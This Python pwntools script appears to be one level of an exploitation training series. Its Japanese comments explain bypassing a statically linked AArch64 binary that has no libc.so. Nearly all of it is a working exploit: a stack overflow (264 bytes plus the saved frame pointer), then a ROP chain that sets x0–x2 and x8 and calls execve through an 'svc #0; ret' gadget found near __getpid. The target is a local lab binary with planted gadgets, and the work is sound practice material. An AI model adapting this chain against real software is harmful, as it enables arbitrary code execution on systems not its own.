"""静的リンクで libc 無し。syscall を直に組む（Lv20）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def run_level20() -> bool:
    """静的リンク版: libc が無いので syscall を直接組む。

    動的リンクの段階は「libc を漏らして system を呼ぶ」方向に伸びたが、静的リンクでは
    libc.so が無いので ret2libc も GOT 書き換えも %s のリークも使えない。代わりに
    libc.a のコードがバイナリ内にあるので、svc #0（syscall）のガジェットは 130 個ある。
    ここでは __getpid の中にある svc #0 ; ret を借りて execve を直に叩く。

    No PIE なのでリークも要らない。main / vuln のフレームには canary を置いていない
    （checksec は libc.a 由来の `__stack_chk_fail` を拾って canary=yes と表示するが、
    この溢れには効かない）。
    """
    elf = ELF("./hello_aarch64_static", checksec=False)
    g = lambda n: elf.symbols[n]
    # svc #0 ; ret をバイナリ内から探す（静的真なら libc.a のコードがそのまま入る）。
    # 自前の gadget_syscall も当たるので、libc.a 側（__getpid の近く）を選ぶ。
    hits = list(elf.search(asm("svc #0; ret")))
    anchor = elf.symbols.get("__getpid", 0)
    svc = min(hits, key=lambda a: abs(a - anchor)) if hits else None
    if svc is None:
        return False

    chain = (p64(g("gadget_set_x0")) + p64(g("binsh"))
             + p64(g("gadget_set_x1")) + p64(g("argv_static"))
             + p64(g("gadget_set_x2")) + p64(0)
             + p64(g("gadget_set_x8")) + p64(221)       # __NR_execve
             + p64(svc))
    payload = b"A" * 264 + b"B" * 8 + chain          # buf+264 が保存 x29、+272 が x30

    io = process("./hello_aarch64_static")
    io.send(payload)
    io.shutdown("send")
    out = io.recvall(timeout=6).decode(errors="replace")
    log.success(f"execve via libc.a の svc={svc:#x}（PIE 無し・libc.so 無し）")
    print(out[-200:])
    return stage_marker(20) in out


def run() -> bool:
    return run_level20()
